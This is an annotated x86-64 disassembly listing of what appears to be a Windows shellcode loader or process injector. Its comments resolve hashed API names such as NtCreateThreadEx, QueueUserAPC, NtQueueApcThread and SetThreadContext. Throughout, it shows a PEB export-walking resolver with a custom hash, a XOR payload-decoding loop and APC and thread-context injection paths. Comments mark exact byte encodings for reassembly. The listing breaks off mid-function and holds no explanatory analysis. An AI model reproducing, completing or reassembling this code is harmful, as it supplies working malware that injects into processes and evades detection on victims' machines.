000007a3: 49 8b 55 48                mov rdx, qword ptr [r13 + 0x48]
000007a7: 45 89 f9                   mov r9d, r15d
000007aa: 49 89 d8                   mov r8, rbx
000007ad: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
000007b2: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000007b9: 41 ff 94 24 b8 00 00 00    call qword ptr [r12 + 0xb8]
000007c1: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000007ca: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000007ce: 49 89 f8                   mov r8, rdi
000007d1: 31 d2                      xor edx, edx
000007d3: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000007d7: 41 ff 94 24 c8 00 00 00    call qword ptr [r12 + 0xc8]
000007df: 4d 8b 04 24                mov r8, qword ptr [r12]
000007e3: ba d8 8a 7f 7d             mov edx, 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
000007e8: 4c 89 e1                   mov rcx, r12
000007eb: e8 60 07 00 00             call 0xf50
000007f0: 83 7e 18 02                cmp dword ptr [rsi + 0x18], 2
000007f4: 49 89 45 70                mov qword ptr [r13 + 0x70], rax
000007f8: 0f 84 7a 01 00 00          je 0x978
000007fe: 4d 8b 04 24                mov r8, qword ptr [r12]
00000802: ba 58 3f 1c d9             mov edx, 0xd91c3f58   ; API hash 0xd91c3f58 -> NtCreateThreadEx
00000807: 4c 89 e1                   mov rcx, r12
0000080a: e8 41 07 00 00             call 0xf50
0000080f: 41 b8 01 00 00 00          mov r8d, 1
00000815: 31 d2                      xor edx, edx
00000817: 49 89 84 24 00 01 00 00    mov qword ptr [r12 + 0x100], rax
0000081f: 48 89 c1                   mov rcx, rax
00000822: e8 d9 0f 00 00             call 0x1800
00000827: 49 8b 8c 24 00 01 00 00    mov rcx, qword ptr [r12 + 0x100]
0000082f: 66 41 89 84 24 08 01 00 00 mov word ptr [r12 + 0x108], ax
00000838: e8 f3 0b 00 00             call 0x1430
0000083d: 4d 8b 04 24                mov r8, qword ptr [r12]
00000841: ba 37 2c 70 5b             mov edx, 0x5b702c37   ; API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p["
00000846: 4c 89 e1                   mov rcx, r12
00000849: 49 89 84 24 10 01 00 00    mov qword ptr [r12 + 0x110], rax
00000851: e8 fa 06 00 00             call 0xf50
00000856: 31 d2                      xor edx, edx
00000858: 41 b8 01 00 00 00          mov r8d, 1
0000085e: 49 89 84 24 30 01 00 00    mov qword ptr [r12 + 0x130], rax
00000866: 48 89 c1                   mov rcx, rax
00000869: e8 92 0f 00 00             call 0x1800
0000086e: 49 8b 8c 24 30 01 00 00    mov rcx, qword ptr [r12 + 0x130]
00000876: 66 41 89 84 24 38 01 00 00 mov word ptr [r12 + 0x138], ax
0000087f: e8 ac 0b 00 00             call 0x1430
00000884: 48 8b 56 24                mov rdx, qword ptr [rsi + 0x24]
00000888: 49 89 84 24 40 01 00 00    mov qword ptr [r12 + 0x140], rax
00000890: 48 85 d2                   test rdx, rdx
00000893: 0f 84 a7 01 00 00          je 0xa40
00000899: 8b 4e 20                   mov ecx, dword ptr [rsi + 0x20]
0000089c: 85 c9                      test ecx, ecx
0000089e: 74 21                      je 0x8c1
000008a0: 31 c0                      xor eax, eax
000008a2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000008a8: 30 0c 02                   xor byte ptr [rdx + rax], cl
000008ab: 8b 4e 20                   mov ecx, dword ptr [rsi + 0x20]
000008ae: 48 83 c0 01                add rax, 1
000008b2: 48 8b 56 24                mov rdx, qword ptr [rsi + 0x24]
000008b6: 39 c1                      cmp ecx, eax
000008b8: 77 ee                      ja 0x8a8
000008ba: 31 c9                      xor ecx, ecx
000008bc: 48 85 d2                   test rdx, rdx
000008bf: 74 0b                      je 0x8cc
000008c1: 4c 89 e1                   mov rcx, r12
000008c4: e8 b7 03 00 00             call 0xc80
000008c9: 48 89 c1                   mov rcx, rax
000008cc: 8b 46 1c                   mov eax, dword ptr [rsi + 0x1c]
000008cf: 48 01 c8                   add rax, rcx
000008d2: 49 89 45 70                mov qword ptr [r13 + 0x70], rax
000008d6: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
000008df: 45 31 c9                   xor r9d, r9d
000008e2: 4c 89 e1                   mov rcx, r12
000008e5: 48 8d 94 24 a0 00 00 00    lea rdx, [rsp + 0xa0]
000008ed: 48 c7 44 24 50 00 00 02 00 mov qword ptr [rsp + 0x50], 0x20000
000008f6: 41 b8 ff 03 1f 00          mov r8d, 0x1f03ff
000008fc: 48 c7 44 24 48 00 00 02 00 mov qword ptr [rsp + 0x48], 0x20000
00000905: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
0000090e: c7 44 24 38 01 00 00 00    mov dword ptr [rsp + 0x38], 1
00000916: 4c 89 6c 24 30             mov qword ptr [rsp + 0x30], r13
0000091b: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00000920: 48 c7 44 24 20 ff ff ff ff mov qword ptr [rsp + 0x20], 0xffffffffffffffff
00000929: 48 c7 84 24 a0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xa0], 0
00000935: e8 66 27 00 00             call 0x30a0
0000093a: 85 c0                      test eax, eax
0000093c: 75 23                      jne 0x961
0000093e: 8b 46 18                   mov eax, dword ptr [rsi + 0x18]
00000941: 85 c0                      test eax, eax
00000943: 74 66                      je 0x9ab
00000945: 83 f8 01                   cmp eax, 1
00000948: 0f 84 fb 00 00 00          je 0xa49
0000094e: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000956: 45 31 c0                   xor r8d, r8d
00000959: 4c 89 e1                   mov rcx, r12
0000095c: e8 9f 25 00 00             call 0x2f00
00000961: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00000965: 5b                         pop rbx
00000966: 5e                         pop rsi
00000967: 5f                         pop rdi
00000968: 41 5c                      pop r12
0000096a: 41 5d                      pop r13
0000096c: 41 5e                      pop r14
0000096e: 41 5f                      pop r15
00000970: 5d                         pop rbp
00000971: c3                         ret
00000972: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000978: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
0000097d: 4c 89 e9                   mov rcx, r13
00000980: ff d0                      call rax
00000982: eb dd                      jmp 0x961
00000984: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000988: 49 8b 84 24 88 01 00 00    mov rax, qword ptr [r12 + 0x188]
00000990: 45 31 c0                   xor r8d, r8d
00000993: 31 d2                      xor edx, edx
00000995: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
0000099c: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000009a1: e8 9b f6 ff ff             call 0x41
000009a6: e9 ff fc ff ff             jmp 0x6aa
000009ab: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
000009b0: 4c 89 e1                   mov rcx, r12
000009b3: ba 11 32 e6 ed             mov edx, 0xede63211   ; API hash 0xede63211 -> QueueUserAPC
000009b8: e8 93 05 00 00             call 0xf50
000009bd: 4d 8b 04 24                mov r8, qword ptr [r12]
000009c1: 4c 89 e1                   mov rcx, r12
000009c4: ba ce 1d 0d c8             mov edx, 0xc80d1dce   ; API hash 0xc80d1dce -> NtQueueApcThread
000009c9: 49 89 84 24 80 00 00 00    mov qword ptr [r12 + 0x80], rax
000009d1: e8 7a 05 00 00             call 0xf50
000009d6: 31 d2                      xor edx, edx
000009d8: 41 b8 01 00 00 00          mov r8d, 1
000009de: 49 89 84 24 18 01 00 00    mov qword ptr [r12 + 0x118], rax
000009e6: 48 89 c1                   mov rcx, rax
000009e9: e8 12 0e 00 00             call 0x1800
000009ee: 49 8b 8c 24 18 01 00 00    mov rcx, qword ptr [r12 + 0x118]
000009f6: 66 41 89 84 24 20 01 00 00 mov word ptr [r12 + 0x120], ax
000009ff: e8 2c 0a 00 00             call 0x1430
00000a04: 4c 8b 44 24 60             mov r8, qword ptr [rsp + 0x60]
00000a09: 4d 89 e9                   mov r9, r13
00000a0c: 4c 89 e1                   mov rcx, r12
00000a0f: 49 89 84 24 28 01 00 00    mov qword ptr [r12 + 0x128], rax
00000a17: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000a1f: c7 44 24 28 00 00 00 00    mov dword ptr [rsp + 0x28], 0
00000a27: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00000a30: e8 fb 29 00 00             call 0x3430
00000a35: e9 14 ff ff ff             jmp 0x94e
00000a3a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000a40: 49 8b 45 70                mov rax, qword ptr [r13 + 0x70]
00000a44: e9 8d fe ff ff             jmp 0x8d6
00000a49: 4d 8b 04 24                mov r8, qword ptr [r12]
00000a4d: 4c 89 e1                   mov rcx, r12
00000a50: ba 9f e3 56 50             mov edx, 0x5056e39f   ; API hash 0x5056e39f -> NtGetContextThread
00000a55: e8 f6 04 00 00             call 0xf50
00000a5a: 31 d2                      xor edx, edx
00000a5c: 41 b8 01 00 00 00          mov r8d, 1
00000a62: 49 89 84 24 c0 01 00 00    mov qword ptr [r12 + 0x1c0], rax
00000a6a: 48 89 c1                   mov rcx, rax
00000a6d: e8 8e 0d 00 00             call 0x1800
00000a72: 49 8b 8c 24 c0 01 00 00    mov rcx, qword ptr [r12 + 0x1c0]
00000a7a: 66 41 89 84 24 c8 01 00 00 mov word ptr [r12 + 0x1c8], ax
00000a83: e8 a8 09 00 00             call 0x1430
00000a88: 4d 8b 04 24                mov r8, qword ptr [r12]
00000a8c: 4c 89 e1                   mov rcx, r12
00000a8f: ba eb 95 f4 d3             mov edx, 0xd3f495eb   ; API hash 0xd3f495eb -> NtSetContextThread
00000a94: 49 89 84 24 d0 01 00 00    mov qword ptr [r12 + 0x1d0], rax
00000a9c: e8 af 04 00 00             call 0xf50
00000aa1: 31 d2                      xor edx, edx
00000aa3: 41 b8 01 00 00 00          mov r8d, 1
00000aa9: 49 89 84 24 d8 01 00 00    mov qword ptr [r12 + 0x1d8], rax
00000ab1: 48 89 c1                   mov rcx, rax
00000ab4: e8 47 0d 00 00             call 0x1800
00000ab9: 49 8b 8c 24 d8 01 00 00    mov rcx, qword ptr [r12 + 0x1d8]
00000ac1: 66 41 89 84 24 e0 01 00 00 mov word ptr [r12 + 0x1e0], ax
00000aca: e8 61 09 00 00             call 0x1430
00000acf: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
00000ad4: 4c 89 e1                   mov rcx, r12
00000ad7: ba 08 50 f8 5b             mov edx, 0x5bf85008   ; API hash 0x5bf85008 -> GetThreadContext
00000adc: 49 89 84 24 e8 01 00 00    mov qword ptr [r12 + 0x1e8], rax
00000ae4: e8 67 04 00 00             call 0xf50
00000ae9: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
00000aee: 4c 89 e1                   mov rcx, r12
00000af1: ba 26 e6 8e 62             mov edx, 0x628ee626   ; API hash 0x628ee626 -> SetThreadContext
00000af6: 49 89 84 24 88 00 00 00    mov qword ptr [r12 + 0x88], rax
00000afe: e8 4d 04 00 00             call 0xf50
00000b03: 31 c9                      xor ecx, ecx
00000b05: ba d0 04 00 00             mov edx, 0x4d0
00000b0a: 49 89 84 24 90 00 00 00    mov qword ptr [r12 + 0x90], rax
00000b12: e8 e9 0d 00 00             call 0x1900
00000b17: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000b1f: 4c 89 e1                   mov rcx, r12
00000b22: c7 40 30 0b 00 10 00       mov dword ptr [rax + 0x30], 0x10000b
00000b29: 49 89 c0                   mov r8, rax
00000b2c: 48 89 c3                   mov rbx, rax
00000b2f: e8 ec 26 00 00             call 0x3220
00000b34: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
00000b39: 49 89 d8                   mov r8, rbx
00000b3c: 4c 89 e1                   mov rcx, r12
00000b3f: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000b47: 48 89 83 80 00 00 00       mov qword ptr [rbx + 0x80], rax
00000b4e: e8 bd 29 00 00             call 0x3510
00000b53: e9 f6 fd ff ff             jmp 0x94e
00000b58: 90                         nop
00000b59: 90                         nop
00000b5a: 90                         nop
00000b5b: 90                         nop
00000b5c: 90                         nop
00000b5d: 90                         nop
00000b5e: 90                         nop
00000b5f: 90                         nop
00000b60: 41 57                      push r15
00000b62: 41 56                      push r14
00000b64: 41 55                      push r13
00000b66: 41 54                      push r12
00000b68: 55                         push rbp
00000b69: 57                         push rdi
00000b6a: 48 89 d7                   mov rdi, rdx
00000b6d: 56                         push rsi
00000b6e: 48 89 ce                   mov rsi, rcx
00000b71: 48 89 d1                   mov rcx, rdx
00000b74: 53                         push rbx
00000b75: 48 83 ec 28                sub rsp, 0x28
00000b79: e8 42 20 00 00             call 0x2bc0
00000b7e: c7 86 18 02 00 00 00 00 00 00 mov dword ptr [rsi + 0x218], 0
00000b88: 85 c0                      test eax, eax
00000b8a: 0f 8e b3 00 00 00          jle 0xc43
00000b90: 44 8d 70 ff                lea r14d, [rax - 1]
00000b94: 31 db                      xor ebx, ebx
00000b96: 31 ed                      xor ebp, ebp
00000b98: eb 16                      jmp 0xbb0
00000b9a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000ba0: 48 8d 43 01                lea rax, [rbx + 1]
00000ba4: 49 39 de                   cmp r14, rbx
00000ba7: 0f 84 96 00 00 00          je 0xc43
00000bad: 48 89 c3                   mov rbx, rax
00000bb0: 80 3c 1f 2c                cmp byte ptr [rdi + rbx], 0x2c
00000bb4: 44 8d 6b 01                lea r13d, [rbx + 1]
00000bb8: 75 e6                      jne 0xba0
00000bba: 41 89 df                   mov r15d, ebx
00000bbd: 31 c9                      xor ecx, ecx
00000bbf: 41 29 ef                   sub r15d, ebp
00000bc2: 41 8d 57 01                lea edx, [r15 + 1]
00000bc6: e8 35 0d 00 00             call 0x1900
00000bcb: 48 63 d5                   movsxd rdx, ebp
00000bce: 4d 63 c7                   movsxd r8, r15d
00000bd1: 48 01 fa                   add rdx, rdi
00000bd4: 49 89 c4                   mov r12, rax
00000bd7: 48 89 c1                   mov rcx, rax
00000bda: e8 61 1f 00 00             call 0x2b40
00000bdf: 4c 89 e2                   mov rdx, r12
00000be2: 48 89 f1                   mov rcx, rsi
00000be5: 48 63 ae 18 02 00 00       movsxd rbp, dword ptr [rsi + 0x218]
00000bec: e8 0f 0e 00 00             call 0x1a00
00000bf1: 48 63 96 18 02 00 00       movsxd rdx, dword ptr [rsi + 0x218]
00000bf8: 48 89 84 ee 20 02 00 00    mov qword ptr [rsi + rbp*8 + 0x220], rax
00000c00: 48 83 bc d6 20 02 00 00 00 cmp qword ptr [rsi + rdx*8 + 0x220], 0
00000c09: 48 89 d0                   mov rax, rdx
00000c0c: 74 09                      je 0xc17
00000c0e: 83 c0 01                   add eax, 1
00000c11: 89 86 18 02 00 00          mov dword ptr [rsi + 0x218], eax
00000c17: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000c20: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00000c24: 4d 89 e0                   mov r8, r12
00000c27: 31 d2                      xor edx, edx
00000c29: 44 89 ed                   mov ebp, r13d
00000c2c: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000c30: ff 96 c8 00 00 00          call qword ptr [rsi + 0xc8]
00000c36: 48 8d 43 01                lea rax, [rbx + 1]
00000c3a: 49 39 de                   cmp r14, rbx
00000c3d: 0f 85 6a ff ff ff          jne 0xbad
00000c43: 48 83 c4 28                add rsp, 0x28
00000c47: 5b                         pop rbx
00000c48: 5e                         pop rsi
00000c49: 5f                         pop rdi
00000c4a: 5d                         pop rbp
00000c4b: 41 5c                      pop r12
00000c4d: 41 5d                      pop r13
00000c4f: 41 5e                      pop r14
00000c51: 41 5f                      pop r15
00000c53: c3                         ret
00000c54: 90                         nop
00000c55: 90                         nop
00000c56: 90                         nop
00000c57: 90                         nop
00000c58: 90                         nop
00000c59: 90                         nop
00000c5a: 90                         nop
00000c5b: 90                         nop
00000c5c: 90                         nop
00000c5d: 90                         nop
00000c5e: 90                         nop
00000c5f: 90                         nop
00000c60: 48 85 d2                   test rdx, rdx
00000c63: 74 0b                      je 0xc70
00000c65: e9 16 00 00 00             jmp 0xc80   ; GAS-encoding override (exact bytes)
00000c6a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000c70: 31 c0                      xor eax, eax
00000c72: c3                         ret
00000c73: 90                         nop
00000c74: 90                         nop
00000c75: 90                         nop
00000c76: 90                         nop
00000c77: 90                         nop
00000c78: 90                         nop
00000c79: 90                         nop
00000c7a: 90                         nop
00000c7b: 90                         nop
00000c7c: 90                         nop
00000c7d: 90                         nop
00000c7e: 90                         nop
00000c7f: 90                         nop
00000c80: 41 55                      push r13
00000c82: 49 89 d5                   mov r13, rdx
00000c85: b8 21 00 00 00             mov eax, 0x21
00000c8a: 41 54                      push r12
00000c8c: 57                         push rdi
00000c8d: 56                         push rsi
00000c8e: 53                         push rbx
00000c8f: 48 89 cb                   mov rbx, rcx
00000c92: 4c 89 e9                   mov rcx, r13
00000c95: 48 83 ec 30                sub rsp, 0x30
00000c99: 48 8d 54 24 2e             lea rdx, [rsp + 0x2e]
00000c9e: 66 89 44 24 2e             mov word ptr [rsp + 0x2e], ax
00000ca3: e8 48 1f 00 00             call 0x2bf0
00000ca8: 49 89 c4                   mov r12, rax
00000cab: 48 8d 48 01                lea rcx, [rax + 1]
00000caf: e8 ec 0b 00 00             call 0x18a0
00000cb4: 4d 29 ec                   sub r12, r13
00000cb7: 31 c9                      xor ecx, ecx
00000cb9: 41 8d 54 24 01             lea edx, [r12 + 1]
00000cbe: 89 c7                      mov edi, eax
00000cc0: e8 3b 0c 00 00             call 0x1900
00000cc5: 45 89 e0                   mov r8d, r12d
00000cc8: 4c 89 ea                   mov rdx, r13
00000ccb: 48 89 c6                   mov rsi, rax
00000cce: 48 89 c1                   mov rcx, rax
00000cd1: e8 6a 1e 00 00             call 0x2b40
00000cd6: 45 31 c0                   xor r8d, r8d
00000cd9: 31 d2                      xor edx, edx
00000cdb: 48 89 f1                   mov rcx, rsi
00000cde: e8 2d 04 00 00             call 0x1110
00000ce3: 49 89 c4                   mov r12, rax
00000ce6: 48 85 c0                   test rax, rax
00000ce9: 74 45                      je 0xd30
00000ceb: 4d 89 e0                   mov r8, r12
00000cee: 89 fa                      mov edx, edi
00000cf0: 48 89 d9                   mov rcx, rbx
00000cf3: e8 58 02 00 00             call 0xf50
00000cf8: 49 89 c4                   mov r12, rax
00000cfb: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000d04: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00000d08: 49 89 f0                   mov r8, rsi
00000d0b: 31 d2                      xor edx, edx
00000d0d: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000d11: ff 93 c8 00 00 00          call qword ptr [rbx + 0xc8]
00000d17: 48 83 c4 30                add rsp, 0x30
00000d1b: 4c 89 e0                   mov rax, r12
00000d1e: 5b                         pop rbx
00000d1f: 5e                         pop rsi
00000d20: 5f                         pop rdi
00000d21: 41 5c                      pop r12
00000d23: 41 5d                      pop r13
00000d25: c3                         ret
00000d26: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000d30: 45 31 c0                   xor r8d, r8d
00000d33: 48 89 f2                   mov rdx, rsi
00000d36: 48 89 d9                   mov rcx, rbx
00000d39: e8 a2 00 00 00             call 0xde0
00000d3e: 49 89 c4                   mov r12, rax
00000d41: 48 85 c0                   test rax, rax
00000d44: 74 b5                      je 0xcfb
00000d46: eb a3                      jmp 0xceb
00000d48: 90                         nop
00000d49: 90                         nop
00000d4a: 90                         nop
00000d4b: 90                         nop
00000d4c: 90                         nop
00000d4d: 90                         nop
00000d4e: 90                         nop
00000d4f: 90                         nop
00000d50: 56                         push rsi
00000d51: 48 89 d6                   mov rsi, rdx
00000d54: ba e4 a9 d8 26             mov edx, 0x26d8a9e4   ; API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime
00000d59: 53                         push rbx
00000d5a: 48 89 cb                   mov rbx, rcx
00000d5d: 48 83 ec 38                sub rsp, 0x38
00000d61: 4c 8b 41 08                mov r8, qword ptr [rcx + 8]
00000d65: e8 e6 01 00 00             call 0xf50
00000d6a: 48 8d 4c 24 28             lea rcx, [rsp + 0x28]
00000d6f: 48 89 83 98 00 00 00       mov qword ptr [rbx + 0x98], rax
00000d76: ff d0                      call rax
00000d78: 8b 4c 24 2c                mov ecx, dword ptr [rsp + 0x2c]
00000d7c: 8b 44 24 28                mov eax, dword ptr [rsp + 0x28]
00000d80: 48 ba bd 42 7a e5 d5 94 bf d6 movabs rdx, 0xd6bf94d5e57a42bd
00000d8a: 48 c1 e1 20                shl rcx, 0x20
00000d8e: 48 01 c1                   add rcx, rax
00000d91: 48 b8 00 80 c1 2a 21 4e 62 fe movabs rax, 0xfe624e212ac18000
00000d9b: 48 01 c1                   add rcx, rax
00000d9e: 48 89 c8                   mov rax, rcx
00000da1: 48 f7 ea                   imul rdx
00000da4: b8 00 00 00 00             mov eax, 0
00000da9: 48 01 ca                   add rdx, rcx
00000dac: 48 c1 f9 3f                sar rcx, 0x3f
00000db0: 48 c1 fa 17                sar rdx, 0x17
00000db4: 48 29 ca                   sub rdx, rcx
00000db7: 48 39 f2                   cmp rdx, rsi
00000dba: 48 0f 4d f0                cmovge rsi, rax
00000dbe: 48 89 b3 d0 02 00 00       mov qword ptr [rbx + 0x2d0], rsi
00000dc5: 48 83 c4 38                add rsp, 0x38
00000dc9: 5b                         pop rbx
00000dca: 5e                         pop rsi
00000dcb: c3                         ret
00000dcc: 90                         nop
00000dcd: 90                         nop
00000dce: 90                         nop
00000dcf: 90                         nop
00000dd0: 8d 41 e0                   lea eax, [rcx - 0x20]
00000dd3: 80 f9 60                   cmp cl, 0x60
00000dd6: 0f 46 c1                   cmovbe eax, ecx
00000dd9: c3                         ret
00000dda: 90                         nop
00000ddb: 90                         nop
00000ddc: 90                         nop
00000ddd: 90                         nop
00000dde: 90                         nop
00000ddf: 90                         nop
00000de0: 55                         push rbp
00000de1: 48 89 e5                   mov rbp, rsp
00000de4: 41 54                      push r12
00000de6: 49 89 d4                   mov r12, rdx
00000de9: ba 85 24 e6 2b             mov edx, 0x2be62485   ; API hash 0x2be62485 -> LoadLibraryExA
00000dee: 56                         push rsi
00000def: 44 89 c6                   mov esi, r8d
00000df2: 53                         push rbx
00000df3: 48 89 cb                   mov rbx, rcx
00000df6: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000dfa: 48 81 ec a0 00 00 00       sub rsp, 0xa0
00000e01: 4c 8b 41 08                mov r8, qword ptr [rcx + 8]
00000e05: e8 46 01 00 00             call 0xf50
00000e0a: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
00000e0f: 48 89 d9                   mov rcx, rbx
00000e12: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00000e17: 48 89 83 b0 00 00 00       mov qword ptr [rbx + 0xb0], rax
00000e1e: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00000e23: 48 63 c6                   movsxd rax, esi
00000e26: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00000e2e: 48 c7 44 24 38 03 00 00 00 mov qword ptr [rsp + 0x38], 3
00000e37: 4c 89 64 24 40             mov qword ptr [rsp + 0x40], r12
00000e3c: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
00000e45: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00000e4a: e8 21 0c 00 00             call 0x1a70
00000e4f: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00000e53: 85 d2                      test edx, edx
00000e55: 75 0e                      jne 0xe65
00000e57: 41 89 f0                   mov r8d, esi
00000e5a: 31 d2                      xor edx, edx
00000e5c: 4c 89 e1                   mov rcx, r12
00000e5f: ff 93 b0 00 00 00          call qword ptr [rbx + 0xb0]
00000e65: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00000e69: 5b                         pop rbx
00000e6a: 5e                         pop rsi
00000e6b: 41 5c                      pop r12
00000e6d: 5d                         pop rbp
00000e6e: c3                         ret
00000e6f: 90                         nop
00000e70: 41 54                      push r12
00000e72: 45 31 c9                   xor r9d, r9d
00000e75: 45 31 e4                   xor r12d, r12d
00000e78: 57                         push rdi
00000e79: 48 89 cf                   mov rdi, rcx
00000e7c: 4c 89 c1                   mov rcx, r8
00000e7f: 41 b8 48 01 00 00          mov r8d, 0x148
00000e85: 56                         push rsi
00000e86: 89 d6                      mov esi, edx
00000e88: 53                         push rbx
00000e89: 89 d3                      mov ebx, edx
00000e8b: 0f b7 d2                   movzx edx, dx
00000e8e: 48 83 ec 48                sub rsp, 0x48
00000e92: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00000e9b: 48 8d 44 24 38             lea rax, [rsp + 0x38]
00000ea0: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00000ea9: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000eae: ff 57 58                   call qword ptr [rdi + 0x58]
00000eb1: 85 c0                      test eax, eax
00000eb3: 75 52                      jne 0xf07
00000eb5: 48 8b 4c 24 38             mov rcx, qword ptr [rsp + 0x38]
00000eba: 49 89 cc                   mov r12, rcx
00000ebd: 48 85 c9                   test rcx, rcx
00000ec0: 75 0f                      jne 0xed1
00000ec2: eb 3b                      jmp 0xeff
00000ec4: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000ec8: 4d 8b 24 24                mov r12, qword ptr [r12]
00000ecc: 4d 85 e4                   test r12, r12
00000ecf: 74 2e                      je 0xeff
00000ed1: 66 41 39 5c 24 10          cmp word ptr [r12 + 0x10], bx
00000ed7: 75 ef                      jne 0xec8
00000ed9: 66 83 fe 10                cmp si, 0x10
00000edd: 74 39                      je 0xf18
00000edf: 4d 8b 64 24 20             mov r12, qword ptr [r12 + 0x20]
00000ee4: 4c 89 e1                   mov rcx, r12
00000ee7: e8 d4 1c 00 00             call 0x2bc0
00000eec: 4c 89 e1                   mov rcx, r12
00000eef: 48 89 c2                   mov rdx, rax
00000ef2: e8 09 0a 00 00             call 0x1900
00000ef7: 48 8b 4c 24 38             mov rcx, qword ptr [rsp + 0x38]
00000efc: 49 89 c4                   mov r12, rax
00000eff: ba 01 00 00 00             mov edx, 1
00000f04: ff 57 60                   call qword ptr [rdi + 0x60]
00000f07: 48 83 c4 48                add rsp, 0x48
00000f0b: 4c 89 e0                   mov rax, r12
00000f0e: 5b                         pop rbx
00000f0f: 5e                         pop rsi
00000f10: 5f                         pop rdi
00000f11: 41 5c                      pop r12
00000f13: c3                         ret
00000f14: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000f18: 4d 8b 64 24 28             mov r12, qword ptr [r12 + 0x28]
00000f1d: eb c5                      jmp 0xee4
00000f1f: 90                         nop
00000f20: 89 c8                      mov eax, ecx
00000f22: 83 f0 09                   xor eax, 9
00000f25: 8d 14 08                   lea edx, [rax + rcx]
00000f28: 89 d0                      mov eax, edx
00000f2a: c1 e0 0d                   shl eax, 0xd
00000f2d: 31 d0                      xor eax, edx
00000f2f: 89 c2                      mov edx, eax
00000f31: c1 ea 13                   shr edx, 0x13
00000f34: 01 d0                      add eax, edx
00000f36: c3                         ret
00000f37: 90                         nop
00000f38: 90                         nop
00000f39: 90                         nop
00000f3a: 90                         nop
00000f3b: 90                         nop
00000f3c: 90                         nop
00000f3d: 90                         nop
00000f3e: 90                         nop
00000f3f: 90                         nop
00000f40: e9 db ff ff ff             jmp 0xf20   ; GAS-encoding override (exact bytes)
00000f45: 90                         nop
00000f46: 90                         nop
00000f47: 90                         nop
00000f48: 90                         nop
00000f49: 90                         nop
00000f4a: 90                         nop
00000f4b: 90                         nop
00000f4c: 90                         nop
00000f4d: 90                         nop
00000f4e: 90                         nop
00000f4f: 90                         nop
; --- API export resolver (PEB export directory walk, custom name hash) ---
00000f50: 55                         push rbp
00000f51: 48 89 e5                   mov rbp, rsp
00000f54: 41 57                      push r15
00000f56: 41 56                      push r14
00000f58: 41 55                      push r13
00000f5a: 41 54                      push r12
00000f5c: 4d 89 c4                   mov r12, r8
00000f5f: 57                         push rdi
00000f60: 56                         push rsi
00000f61: 89 d6                      mov esi, edx
00000f63: 53                         push rbx
00000f64: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000f68: 48 83 ec 50                sub rsp, 0x50
00000f6c: 4d 63 68 3c                movsxd r13, dword ptr [r8 + 0x3c]
00000f70: 48 89 4d 10                mov qword ptr [rbp + 0x10], rcx
00000f74: 4b 8d 44 05 00             lea rax, [r13 + r8]
00000f79: 45 31 ed                   xor r13d, r13d
00000f7c: 8b 98 88 00 00 00          mov ebx, dword ptr [rax + 0x88]
00000f82: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000f87: 4c 01 c3                   add rbx, r8
00000f8a: 8b 43 24                   mov eax, dword ptr [rbx + 0x24]
00000f8d: 8b 7b 20                   mov edi, dword ptr [rbx + 0x20]
00000f90: 89 44 24 2c                mov dword ptr [rsp + 0x2c], eax
